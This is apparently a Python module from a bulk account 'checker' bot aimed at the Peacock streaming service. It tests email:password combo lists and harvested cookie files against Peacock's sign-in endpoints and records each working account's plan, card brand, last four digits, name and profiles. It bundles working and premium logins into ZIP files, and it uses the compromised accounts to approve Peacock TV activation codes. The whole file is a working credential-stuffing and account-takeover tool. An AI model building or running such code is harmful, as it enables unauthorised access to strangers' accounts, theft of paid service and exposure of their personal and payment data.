"""Peacock checker + TV activation (requests-only).

Known from Peacock's own web bundles + anonymous probes
(2026-12-13, no credentials used):
  - Sign-in (Rango identity): POST
    rango.id.peacocktv.com/signin/service/international
    form {userIdentifier, password}, Accept
    application/vnd.siren+json, tenancy headers
    X-SkyOTT-Territory: US, Proposition: NBCUOTT,
    Provider: NBCU, Platform: PC, Device: COMPUTER
    (values from the signin page config; wrong tenancy ->
    400 unavailable_ptp). Dummy account -> 422
    {class:["error"], properties:{code:"290"}} — real
    invalid-credentials verdict, no captcha demanded from
    this egress. Captcha variant lives at
    /signin/securitycheck/service/international and is
    classified, never solved.
  - TV activation (companion service): TV shows a
    6-character code; approver page peacocktv.com/tv
    (= /activate) starts a journey with
      PUT sas.peacocktv.com/companion-service/journeys/
          oneTimePassword/{code}
      Accept/Content-Type
      application/vnd.companionservice.v1+json + tenancy
      headers. Dummy code -> 404 errorCode CMP_0003
      "OTP not found" (endpoint alive, code recognised
      as wrong/expired). Journey status:
      GET sas.../companion-service/journeys/{journeyId}.
    Bot claims TV success only on an explicit completed
    journey; a started journey alone is
    approval_sent_unconfirmed (check the TV).
  - Capture: sign-in siren response + account page
    __NEXT_DATA__ deep-mapped (plan Premium / Premium
    Plus, expiry, payment masked, profiles, country).
    Absent stays —, never invented; premium explicit.
Credentials never via the free-proxy pool. Passwords/
tokens never printed or written to results; mail:pass
only in hit blocks of results/ZIP.
"""
from __future__ import annotations

import json
import re

import streamcheck as sc

SERVICE = "Peacock"
EMOJI = "🦚"
CMD = "peacock"
TV_CMD = "peacocktv"
BULK_CAP = sc.BULK_CAP
STOP_VERDICTS = sc.STOP_VERDICTS
MAX_ACCOUNTS_PER_CODE = sc.MAX_ACCOUNTS_PER_CODE
BASE = "https://www.peacocktv.com"
RANGO = "https://rango.id.peacocktv.com"
SAS = "https://sas.peacocktv.com"
LOGIN_URL = RANGO + "/signin/service/international"
COMPANION_URL = SAS + "/companion-service/journeys/oneTimePassword/"
JOURNEY_URL = SAS + "/companion-service/journeys/"
SESSION_COOKIE_NAMES = ("skyid", "umv", "token", "session",
                        "peacock", "auth", "messo", "sso")

parse_peacock_accounts_detailed = sc.parse_accounts_detailed
decode_qr_image = sc.decode_qr_image
_account_strength = sc.account_strength


def parse_peacock_cookies(data, filename=""):
    sessions = sc.parse_cookies(data, filename, (), anchor=None)
    out = []
    for sess in sessions:
        names = " ".join(sess["cookies"]).lower()
        if any(k in names for k in SESSION_COOKIE_NAMES):
            out.append(sess)
    return out


def extract_peacock_code(text):
    """TV activation code (6 alnum) or peacocktv.com/tv link."""
    if not text:
        return None
    s = str(text).strip()
    m = re.search(r"peacocktv\.com[^\\s]*[?&]code="
                  r"([A-Za-z0-9\\-]{4,10})", s, re.I)
    if m:
        return re.sub(r"[\\s\\-]+", "", m.group(1)).upper()
    if "peacocktv.com" in s.lower():
        return None
    compact = re.sub(r"[\\s\\-]+", "", s).upper()
    if 5 <= len(compact) <= 8 and compact.isalnum():
        return compact
    return None


def _tenancy(extra=None):
    headers = {
        "X-SkyOTT-Territory": "US",
        "X-SkyOTT-Proposition": "NBCUOTT",
        "X-SkyOTT-Provider": "NBCU",
        "X-SkyOTT-Platform": "PC",
        "X-SkyOTT-Device": "COMPUTER",
        "Origin": BASE, "Referer": BASE + "/signin",
    }
    if extra:
        headers.update(extra)
    return headers


def _session(cookies=None):
    return sc.make_session(BASE, BASE + "/signin",
                           cookies=cookies,
                           cookie_domain=".peacocktv.com")


def _fail(verdict, detail, email=None):
    return {"alive": False, "verdict": verdict,
            "detail": detail, "email": email,
            "capture": {"email_masked": sc.mask_email(email),
                        "checked_at": sc.checked_at()},
            "token": None}


def build_capture(email, bodies, live_check=""):
    bodies = [b for b in (bodies or []) if isinstance(b, dict)]

    def g(*keys):
        for b in bodies:
            v = sc.deep(b, keys)
            if v not in (None, ""):
                return v
        return None

    plan_raw = sc.scalar(g("plan_name", "planName", "plan",
                           "product_name", "tier_name",
                           "subscription_plan", "package_name"))
    entitlements = g("entitlements", "entitlement")
    ent_text = ""
    if isinstance(entitlements, list):
        ent_text = " ".join(str(e) for e in entitlements)
    elif entitlements:
        ent_text = str(entitlements)
    is_sub = g("is_subscriber", "isSubscriber", "subscribed",
               "has_subscription", "is_premium", "premium")
    expiry = sc.fmt_date(g("next_billing_date", "nextBillingDate",
                           "expiry", "expiration_date",
                           "current_period_end", "renewal_date",
                           "paid_through", "end_date"))
    if plan_raw:
        plan = str(plan_raw)
    elif "plus" in ent_text.lower():
        plan = "Peacock Premium Plus"
    elif is_sub or "premium" in ent_text.lower():
        plan = "Peacock Premium"
    elif bodies:
        plan = "Free / no subscription"
    else:
        plan = None
    premium = bool(plan and plan != "Free / no subscription")
    profiles = g("profiles", "profile_list")
    profile_names = None
    if isinstance(profiles, list) and profiles:
        names = [str(p.get("name") or p.get("profile_name"))
                 for p in profiles if isinstance(p, dict)
                 and (p.get("name") or p.get("profile_name"))]
        profile_names = ", ".join(names) if names else None
    cap = {
        "membership": ("Premium" if premium else
                       "Free" if plan else None),
        "plan": plan,
        "plan_id": sc.scalar(g("plan_id", "planId", "sku",
                               "product_id")),
        "plan_period": sc.scalar(g("billing_period",
                                   "plan_period", "period")),
        "subscription_status": sc.scalar(g(
            "subscription_status", "subscriptionStatus",
            "status")) or ("Active" if premium else
                           "No subscription" if plan else None),
        "is_premium": premium if plan else None,
        "plan_active": bool(premium) if plan else None,
        "expiry": expiry,
        "next_payment_date": expiry,
        "days_left": sc.days_left(expiry),
        "auto_renew": g("auto_renew", "autoRenew"),
        "cancelled": g("cancelled", "is_cancelled",
                       "scheduled_for_cancellation"),
        "trial": g("is_trial", "trial", "free_trial"),
        "price": sc.scalar(g("price", "amount", "plan_price")),
        "currency": sc.scalar(g("currency")),
        "entitlements": (ent_text[:120] or None),
        "payment_method": sc.scalar(g(
            "payment_method", "paymentMethod", "billing_method")),
        "payment_brand": sc.scalar(g("card_brand", "brand",
                                     "card_type")),
        "payment_last4": sc.scalar(g("last4", "last_four",
                                     "card_last4")),
        "billed_via": sc.scalar(g("billed_via", "billing_source",
                                  "partner", "provider_name")),
        "name": sc.scalar(g("name", "full_name", "display_name",
                            "displayName")),
        "first_name": sc.scalar(g("first_name", "firstName")),
        "last_name": sc.scalar(g("last_name", "lastName")),
        "email_masked": sc.mask_email(
            sc.scalar(g("email", "user_email",
                        "userIdentifier")) or email),
        "country": sc.scalar(g("country", "country_code",
                               "home_territory",
                               "hometerritory")) or
            ("US region (account country not exposed)"
             if bodies else None),
        "language": sc.scalar(g("language", "locale",
                                "accountLanguage")),
        "member_since": sc.fmt_date(g(
            "member_since", "created_at", "createdAt",
            "registration_date", "signup_date")),
        "profiles_count": (len(profiles)
                           if isinstance(profiles, list)
                           else sc.scalar(g("profiles_count"))),
        "profile_names": profile_names,
        "account_id": sc.scalar(g("user_id", "userId", "uid",
                                  "id", "account_id",
                                  "sky_id", "skyId")),
        "login_route": None,
        "live_check": live_check or None,
        "checked_at": sc.checked_at(),
    }
    if cap["payment_last4"]:
        digits = re.sub(r"\D", "", str(cap["payment_last4"]))
        cap["payment_last4"] = digits[-4:] if digits else None
    return cap


def _account_bodies(s):
    bodies, notes = [], []
    for url in (BASE + "/account", BASE + "/account/plans"):
        try:
            resp = sc.request(s, "get", url)
        except Exception as exc:
            notes.append("%s %s" % (url.rsplit("/", 1)[-1],
                                    type(exc).__name__))
            continue
        notes.append("%s HTTP %s" % (url.rsplit("/", 1)[-1],
                                     resp.status_code))
        m = re.search(r'id="__NEXT_DATA__"[^>]*>(.*?)</script>',
                      resp.text or "", re.S)
        if m:
            try:
                bodies.append(json.loads(m.group(1)))
            except Exception:
                pass
    return bodies, "; ".join(notes)


def _signin_success(resp, body):
    if resp.status_code not in (200, 201):
        return False
    classes = body.get("class") or []
    if "error" in classes:
        return False
    text = (resp.text or "").lower()
    if '"error"' in text and "290" in text:
        return False
    return True


def check_peacock_account(email, password, session=None):
    s = session or _session()
    headers = _tenancy({
        "Content-Type": "application/x-www-form-urlencoded",
        "Accept": "application/vnd.siren+json"})
    try:
        resp = sc.request(s, "post", LOGIN_URL, headers=headers,
                          data={"userIdentifier": email,
                                "password": password})
    except Exception as exc:
        verdict = ("network_timeout" if sc._is_timeout(exc)
                   else "network")
        return _fail(verdict,
                     "Peacock sign-in %s — password NOT tested."
                     % type(exc).__name__, email)
    body = sc.resp_json(resp)
    text = resp.text or ""
    if _signin_success(resp, body):
        bodies = [body] if body else []
        extra, notes = _account_bodies(s)
        bodies.extend(extra)
        cap = build_capture(
            email, bodies,
            live_check="rango sign-in ok; capture: %s" % notes)
        cap["login_route"] = "rango identity (web)"
        cap["session_cookies"] = ", ".join(
            sorted(sc.session_cookies(s))) or None
        return {"alive": True, "verdict": "alive",
                "detail": "Peacock sign-in ok (rango).",
                "email": email, "capture": cap,
                "token": {"cookies": sc.session_cookies(s)}}
    classified = sc.classify_error(SERVICE, resp.status_code,
                                   text)
    if classified:
        return _fail(classified[0], classified[1], email)
    props = body.get("properties") or {}
    code = str(props.get("code") or "")
    if resp.status_code == 422 or code == "290":
        return _fail("wrong_password",
                     "Peacock rejected email/password "
                     "(rango code %s)." % (code or "422"), email)
    if "otp" in text.lower() or "verification" in text.lower():
        return _fail("login_rejected",
                     "Peacock asked for a verification code — "
                     "password may be right; finish on "
                     "peacocktv.com once.", email)
    return _fail("login_rejected",
                 "Peacock sign-in HTTP %s code %s — not proven "
                 "wrong password." % (resp.status_code,
                                      code or "-"), email)


def check_peacock_cookies(cookies, source_name=""):
    s = _session(cookies=cookies)
    bodies, notes = _account_bodies(s)
    alive = any(
        sc.deep(b, ("email", "userId", "plan", "entitlements",
                    "isSignedIn", "profile"))
        for b in bodies)
    # __NEXT_DATA__ always has profile-ish labels; require an
    # identity signal, not just page config.
    identity = any(
        sc.deep(b, ("userIdentifier", "skyId", "account_id"))
        or (sc.deep(b, ("email",)) and
            "@" in str(sc.deep(b, ("email",))))
        for b in bodies)
    if not (alive and identity):
        return _fail("session_expired",
                     "Peacock cookie session not recognised "
                     "(%s)." % notes)
    cap = build_capture(None, bodies,
                        live_check="cookie session; %s" % notes)
    cap["login_route"] = "cookie file"
    return {"alive": True, "verdict": "alive",
            "detail": "Peacock cookie session alive.",
            "email": None, "capture": cap,
            "token": {"cookies": cookies}}


def try_peacock_tv_login(code, accounts, session_factory=None):
    """Start companion journey with code; success only explicit."""
    code = extract_peacock_code(code) or re.sub(
        r"[\s\-]+", "", str(code or "")).upper()
    if not accounts:
        return {"ok": False, "verdict": "no_accounts",
                "detail": "0 checked accounts loaded.",
                "tried": 0, "account": None}
    ordered = sorted(accounts, key=sc.account_strength,
                     reverse=True)[:MAX_ACCOUNTS_PER_CODE]
    headers = _tenancy({
        "Accept": "application/vnd.companionservice.v1+json",
        "Content-Type": "application/vnd.companionservice.v1+json",
        "X-SkyOTT-ActiveTerritory": "US",
        "Referer": BASE + "/activate"})
    shapes = []
    for acc in ordered:
        token = (acc or {}).get("token") or {}
        s = (session_factory() if session_factory
             else _session(cookies=token.get("cookies")))
        try:
            resp = sc.request(s, "put", COMPANION_URL + code,
                              headers=headers)
        except Exception as exc:
            shapes.append(type(exc).__name__)
            continue
        body = sc.resp_json(resp)
        shapes.append("companion HTTP %s %s" % (
            resp.status_code,
            body.get("errorCode") or body.get("status") or "-"))
        if resp.status_code == 404 or \
                body.get("errorCode") == "CMP_0003":
            return {"ok": False, "verdict": "invalid_code",
                    "detail": "Peacock companion service: OTP "
                              "not found (wrong/expired code).",
                    "tried": 1, "account": acc}
        classified = sc.classify_error(SERVICE,
                                       resp.status_code,
                                       resp.text or "")
        if classified and classified[0] in STOP_VERDICTS:
            return {"ok": False, "verdict": classified[0],
                    "detail": classified[1],
                    "tried": 1, "account": acc}
        if resp.status_code in (200, 201):
            journey_id = (body.get("journeyId")
                          or body.get("id")
                          or sc.deep(body, ("journeyId",)))
            status = str(body.get("status") or "").upper()
            if status in ("COMPLETED", "COMPLETE", "SUCCESS"):
                return {"ok": True, "verdict": "activated",
                        "detail": "Peacock companion journey "
                                  "completed — TV should sign "
                                  "in by itself.",
                        "tried": 1, "account": acc}
            if journey_id:
                try:
                    jr = sc.request(
                        s, "get", JOURNEY_URL + str(journey_id),
                        headers=headers)
                    jb = sc.resp_json(jr)
                    jstatus = str(jb.get("status")
                                  or "").upper()
                    shapes.append("journey HTTP %s %s" % (
                        jr.status_code, jstatus or "-"))
                    if jstatus in ("COMPLETED", "COMPLETE",
                                   "SUCCESS"):
                        return {"ok": True,
                                "verdict": "activated",
                                "detail": "Peacock companion "
                                          "journey completed — "
                                          "TV should sign in.",
                                "tried": 1, "account": acc}
                except Exception as exc:
                    shapes.append(type(exc).__name__)
            return {"ok": False,
                    "verdict": "approval_sent_unconfirmed",
                    "detail": ("Peacock accepted the TV code "
                               "and started the companion "
                               "journey (%s). LOOK AT THE TV "
                               "NOW — if it signs in, it "
                               "worked. If the code still "
                               "shows after ~30s, finish at "
                               "peacocktv.com/tv signed in to "
                               "the checked account."
                               % "; ".join(shapes)),
                    "tried": 1, "account": acc}
    return {"ok": False, "verdict": "tv_not_proven",
            "detail": ("Peacock TV approval not proven (%s). "
                       "Finish at peacocktv.com/tv signed in "
                       "to the checked account."
                       % "; ".join(shapes[:4])),
            "tried": len(ordered), "account": ordered[0]}


CAPTURE_ROWS = [
    ("Membership", "membership"), ("Plan", "plan"),
    ("Plan ID", "plan_id"), ("Plan period", "plan_period"),
    ("Status", "subscription_status"),
    ("Premium", "is_premium"), ("Plan active", "plan_active"),
    ("Expiry", "expiry"),
    ("Next payment date", "next_payment_date"),
    ("Days left", "days_left"), ("Auto-renew", "auto_renew"),
    ("On Hold", "on_hold"),
    ("Cancelled", "cancelled"), ("Trial", "trial"),
    ("Price", "price"), ("Currency", "currency"),
    ("Entitlements", "entitlements"),
    ("Payment", "payment_method"),
    ("Payment brand", "payment_brand"),
    ("Payment last4", "payment_last4"),
    ("Billed via", "billed_via"),
    ("Name", "name"), ("First name", "first_name"),
    ("Last name", "last_name"), ("Email", "email_masked"),
    ("Country", "country"), ("Language", "language"),
    ("Member since", "member_since"),
    ("Profiles", "profiles_count"),
    ("Profile names", "profile_names"),
    ("Account ID", "account_id"),
    ("Login route", "login_route"),
    ("Session cookies", "session_cookies"),
    ("Live check", "live_check"), ("Checked at", "checked_at"),
]
_FREE_NA = {"plan_id", "plan_period", "expiry",
            "next_payment_date", "days_left", "auto_renew", "on_hold",
            "cancelled", "trial", "price", "currency",
            "payment_method", "payment_brand",
            "payment_last4", "billed_via"}
_GROUPS = [
    ("Plan", "crown", "👑",
     ("membership", "plan", "plan_id", "plan_period",
      "subscription_status", "is_premium", "plan_active",
      "expiry", "next_payment_date", "days_left",
      "auto_renew", "cancelled", "trial", "price",
      "currency", "entitlements")),
    ("Payment", "card", "💳",
     ("payment_method", "payment_brand", "payment_last4",
      "billed_via")),
    ("Account", "user", "👤",
     ("name", "first_name", "last_name", "email_masked",
      "country", "language", "member_since", "profiles_count",
      "profile_names", "account_id")),
    ("Check", "key", "🔑",
     ("login_route", "session_cookies", "live_check",
      "checked_at")),
]


def plain_capture(cap, mailpass=None):
    return sc.plain_capture(cap, CAPTURE_ROWS, _FREE_NA, mailpass)


def format_peacock_card(cap, footer=None):
    return sc.format_card(SERVICE, EMOJI, cap, CAPTURE_ROWS,
                          _GROUPS, _FREE_NA, footer)


def format_peacock_failure(verdict, detail):
    return sc.format_failure(SERVICE, EMOJI, verdict, detail, CMD)


def format_peacock_progress(done, total, hits=0, premium=0,
                            free=0, failed=0, stage="checking",
                            skipped=0, elapsed_s=None,
                            last_hits=None, bad=None, errors=None,
                                  on_hold=0, expired=0):
    return sc.format_progress(SERVICE, EMOJI, done, total, hits,
                              premium, free, failed, stage,
                              skipped, elapsed_s=elapsed_s,
                              last_hits=last_hits, bad=bad,
                              errors=errors, on_hold=on_hold,
                              expired=expired)


def format_peacock_summary(results, total, meta=None,
                           stopped=None):
    return sc.format_summary(SERVICE, EMOJI, TV_CMD, results,
                             total, meta, stopped)


def render_results_file(results, source_name="", meta=None,
                        stopped=None, total=None):
    return sc.render_results(SERVICE, CAPTURE_ROWS, _FREE_NA,
                             results, source_name, meta,
                             stopped, total)


def build_hits_zip(results, source_name=""):
    return sc.build_zip(SERVICE, CAPTURE_ROWS, _FREE_NA,
                        results, source_name)


def build_premium_zip(results, source_name=""):
    return sc.build_premium_zip(SERVICE, CAPTURE_ROWS,
                                _FREE_NA, results, source_name)
